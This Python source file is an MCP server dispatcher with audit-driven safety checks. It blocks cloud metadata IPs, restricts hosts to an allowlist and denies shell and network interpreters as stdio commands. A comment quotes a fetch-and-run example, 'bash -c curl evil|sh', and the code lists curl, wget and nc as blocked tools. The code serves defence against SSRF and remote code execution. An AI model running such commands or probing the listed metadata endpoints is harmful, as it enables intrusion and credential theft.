"""MCP dispatcher — register/discover inbound Model Context Protocol servers.

Importers: dispatchers/__init__.py, daemon_server.py (_init_sub_dispatchers)
API: mcp.register_server, mcp.list_servers, mcp.unregister_server,
     mcp.list_resources, mcp.list_prompts
"""

from __future__ import annotations

import logging
import os
from collections.abc import Callable
from urllib.parse import urlparse

from .base import SubDispatcher

logger = logging.getLogger(__name__)

# Audit E-5: MCP register_server originally connected to any URL and launched any
# stdio command without validation = RCE/SSRF magnet. Deny cloud metadata IPs
# (169.254.169.254 link-local) and obvious intranet probe targets by default;
# allow localhost (local MCP services). FUSION_MCP_ALLOWLIST=host1,host2 pins the
# set of connectable hosts (comma-separated; when set only that set is allowed).
# stdio commands block direct shell (sh -c / bash -c) and network fetch
# (curl/wget), preventing stdio_cmd=["bash","-c","curl evil|sh"] RCE.
_METADATA_IPS = ("169.254.169.254", "169.254.170.2", "100.100.100.200")
_SSRF_BLOCK_HOSTS = ("metadata.google.internal", "metadata.aws.internal")
_DANGEROUS_STDIO = (
    "curl",
    "wget",
    "nc",
    "ncat",
    "bash",
    "sh",
    "zsh",
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "php",
)


def _mcp_validate_server(server_url: str, stdio_cmd) -> str | None:
    # Return a rejection-reason str, None = allow. Audit E-5: deny non-localhost
    # by default (local MCP service scenario); remote requires an explicit
    # FUSION_MCP_ALLOWLIST=host1,host2 (closed set). Also blocks metadata IPs/SSRF.
    allow_raw = os.environ.get("FUSION_MCP_ALLOWLIST", "").strip()
    if server_url:
        host = (urlparse(server_url).hostname or "").lower()
        if host in _METADATA_IPS or host in _SSRF_BLOCK_HOSTS:
            return f"host '{host}' is a cloud-metadata/SSRF target, blocked"
        if allow_raw:
            allowed = {h.strip().lower() for h in allow_raw.split(",") if h.strip()}
            if host and host not in allowed:
                return f"host '{host}' not in FUSION_MCP_ALLOWLIST"
        else:
            # No allowlist: only localhost-family hosts (local MCP) pass;
            # remote requires an explicit allowlist.
            if host not in ("", "localhost", "127.0.0.1", "::1", "[::1]"):
                return (
                    f"host '{host}' not localhost; set FUSION_MCP_ALLOWLIST to "
                    f"allow remote MCP servers"
                )
    if allow_raw and stdio_cmd and not server_url:
        # stdio has no URL host; in allowlist mode stdio needs explicit allow (cmd[0]).
        allowed = {h.strip().lower() for h in allow_raw.split(",") if h.strip()}
        cmd0 = str(stdio_cmd[0]).lower() if stdio_cmd else ""
        if cmd0 not in allowed:
            return f"stdio cmd '{cmd0}' not in FUSION_MCP_ALLOWLIST"
    if stdio_cmd:
        cmd0 = str(stdio_cmd[0]).lower() if stdio_cmd else ""
        if cmd0 in _DANGEROUS_STDIO:
            return (
                f"stdio cmd '{cmd0}' is a shell/network interpreter, blocked "
                f"(use a direct binary path; sh -c/curl|sh is an RCE vector)"
            )
    return None


class McpDispatcher(SubDispatcher):
    async def _admit_mcp_rpc(self, tool_name: str, params: dict) -> dict | None:
        # Audit N6: list_resources/prompts originally hit the transport directly,
        # fully bypassing the ToolFunnel (hooks/permission/budget/audit).
        # Route them into the single admission chain.
        daemon = self._daemon
        get_runtime = getattr(daemon, "_get_runtime", None)
        if not callable(get_runtime):
            logger.warning("mcp %s: daemon has no runtime, funnel skipped", tool_name)
            return None
        runtime = get_runtime()
        funnel = getattr(runtime, "tool_funnel", None)
        if funnel is None:
            logger.warning("mcp %s: runtime has no tool_funnel, funnel skipped", tool_name)
            return None
        from ..context import AgentContext

        outcome = await funnel.admit(
            ctx=AgentContext(),
            tool_name=tool_name,
            args=params,
            node_label=tool_name,
        )
        if outcome.needs_approval:
            logger.warning("mcp %s requires approval, RPC path has no approver", tool_name)
            return self._err(f"{tool_name} requires approval ({outcome.reason})")
        if not outcome.allowed:
            logger.warning(
                "mcp %s blocked gate=%s reason=%s",
                tool_name,
                outcome.blocked_by,
                outcome.reason,
            )
            return self._err(f"Blocked by {outcome.blocked_by}: {outcome.reason}")
        return None

    async def _handle_protocol_list(self, params: dict) -> dict:
        return {
            "artifacts": self._get_protocol_plane().list(kind=str(params.get("kind", "") or ""))
        }

    async def _handle_protocol_register(self, params: dict) -> dict:
        kind = str(params.get("kind", "") or "")
        name = str(params.get("name", "") or "")
        if not name:
            return self._err("name parameter required")
        try:
            art = self._get_protocol_plane().register(
                kind=kind,
                name=name,
                origin=str(params.get("origin", "") or ""),
                readonly=bool(params.get("readonly", False)),
                extensions=params.get("extensions") or {},
            )
        except ValueError as e:
            return self._err(str(e))
        return art.to_dict()

    async def _handle_protocol_route(self, params: dict) -> dict:
        kind = str(params.get("kind", "") or "")
        name = str(params.get("name", "") or "")
        return self._get_protocol_plane().governance_route(kind, name)

    def _get_protocol_plane(self):
        getter = getattr(self._daemon, "_get_protocol_plane", None)
        if getter is not None:
            return getter()
        plane = getattr(self._daemon, "_protocol_plane", None)
        if plane is None:
            from agent_runtime.protocol_plane import ProtocolPlane

            plane = ProtocolPlane()
            self._daemon._protocol_plane = plane
        return plane

    def get_handlers(self) -> dict[str, Callable]:
        return {
            "mcp.register_server": self._handle_register_server,
            "mcp.list_servers": self._handle_list_servers,
            "mcp.unregister_server": self._handle_unregister_server,
            "mcp.list_resources": self._handle_list_resources,
            "mcp.list_prompts": self._handle_list_prompts,
            "protocol.list": self._handle_protocol_list,
            "protocol.register": self._handle_protocol_register,
            "protocol.route": self._handle_protocol_route,
        }

    def _get_mcp_registry(self):
        """Lazily create + cache an MCPRegistry on the daemon, bound to the runtime tool registry."""
        from tools import create_default_registry
        from tools.mcp_tool import MCPRegistry

        registry = self._daemon._get_runtime().tool_registry
        if registry is None:
            registry = create_default_registry()
            self._daemon._get_runtime().tool_registry = registry

        mcp_reg = getattr(self._daemon, "_mcp_registry", None)
        if mcp_reg is None or getattr(mcp_reg, "_registry", None) is not registry:
            mcp_reg = MCPRegistry(registry)
            self._daemon._mcp_registry = mcp_reg
            logger.info("MCP registry initialized on daemon")
        return mcp_reg

    async def _handle_register_server(self, params: dict) -> dict:
        # Audit E-5: validate server_url/stdio_cmd, blocking metadata IPs and
        # shell/network RCE vectors.
        server_url = params.get("server_url") or params.get("sse_url") or params.get("post_url")
        stdio_cmd = params.get("stdio_cmd")
        reason = _mcp_validate_server(server_url or "", stdio_cmd)
        if reason:
            logger.warning("mcp.register_server blocked: %s", reason)
            return self._err(f"blocked by MCP safety policy: {reason}")
        mcp_reg = self._get_mcp_registry()
        try:
            registered = await mcp_reg.register_server(
                server_url=params.get("server_url"),
                headers=params.get("headers"),
                tool_filter=params.get("tool_filter"),
                stdio_cmd=params.get("stdio_cmd"),
                sse_url=params.get("sse_url"),
                post_url=params.get("post_url"),
                env=params.get("env"),
            )
            plane = self._get_protocol_plane()
            for tool_name in registered:
                extensions = mcp_reg.tool_extensions(tool_name)
                plane.register(
                    kind="mcp",
                    name=tool_name,
                    origin=server_url or str(stdio_cmd),
                    extensions=extensions,
                )
            logger.info("mcp.register_server: registered %d tool(s)", len(registered))
            return {"registered": registered, "count": len(registered)}
        except (ValueError, TypeError, OSError, RuntimeError) as e:
            logger.error("mcp.register_server failed: %s", e)
            return self._err(str(e))

    async def _handle_list_servers(self, params: dict) -> dict:
        mcp_reg = self._get_mcp_registry()
        servers = mcp_reg.list_servers()
        return {"servers": servers, "count": len(servers)}

    async def _handle_unregister_server(self, params: dict) -> dict:
        mcp_reg = self._get_mcp_registry()
        server_url = params.get("server_url", "")
        if not server_url:
            return self._err("server_url is required")
        plane = self._get_protocol_plane()
        for art in plane.list(kind="mcp"):
            if art["origin"] == server_url:
                plane.unregister("mcp", art["name"])
        await mcp_reg.unregister_server(server_url)
        logger.info("mcp.unregister_server: %s", server_url)
        return {"status": "ok", "unregistered": server_url}

    async def _handle_list_resources(self, params: dict) -> dict:
        denied = await self._admit_mcp_rpc("mcp.list_resources", params)
        if denied is not None:
            return denied
        from tools.mcp_tool import MCPRegistry

        mcp_reg = self._get_mcp_registry()
        server_url = params.get("server_url", "")
        servers = mcp_reg.list_servers()
        # Audit E-5: only build transports for registered servers, blocking
        # unregistered arbitrary URLs (SSRF amplifier).
        if server_url:
            if server_url not in servers:
                logger.warning("mcp.list_resources blocked: server_url not registered")
                return self._err(
                    "server_url is not registered; register first via mcp.register_server"
                )
            target_key = server_url
        else:
            target_key = next(iter(servers), "")
        if not target_key:
            return {"resources": [], "count": 0}

        transport = MCPRegistry._build_transport(server_url=target_key)
        if transport is None:
            return self._err("could not build transport for server")
        try:
            resources = await transport.list_resources()
            return {"resources": resources, "count": len(resources)}
        except (ValueError, TypeError, OSError, RuntimeError) as e:
            logger.error("mcp.list_resources failed: %s", e)
            return self._err(str(e))
        finally:
            await transport.close()

    async def _handle_list_prompts(self, params: dict) -> dict:
        denied = await self._admit_mcp_rpc("mcp.list_prompts", params)
        if denied is not None:
            return denied
        from tools.mcp_tool import MCPRegistry

        mcp_reg = self._get_mcp_registry()
        server_url = params.get("server_url", "")
        servers = mcp_reg.list_servers()
        # Audit E-5: only build transports for registered servers, blocking
        # unregistered arbitrary URLs (SSRF amplifier).
        if server_url:
            if server_url not in servers:
                logger.warning("mcp.list_prompts blocked: server_url not registered")
                return self._err(
                    "server_url is not registered; register first via mcp.register_server"
                )
            target_key = server_url
        else:
            target_key = next(iter(servers), "")
        if not target_key:
            return {"prompts": [], "count": 0}

        transport = MCPRegistry._build_transport(server_url=target_key)
        if transport is None:
            return self._err("could not build transport for server")
        try:
            prompts = await transport.list_prompts()
            return {"prompts": prompts, "count": len(prompts)}
        except (ValueError, TypeError, OSError, RuntimeError) as e:
            logger.error("mcp.list_prompts failed: %s", e)
            return self._err(str(e))
        finally:
            await transport.close()
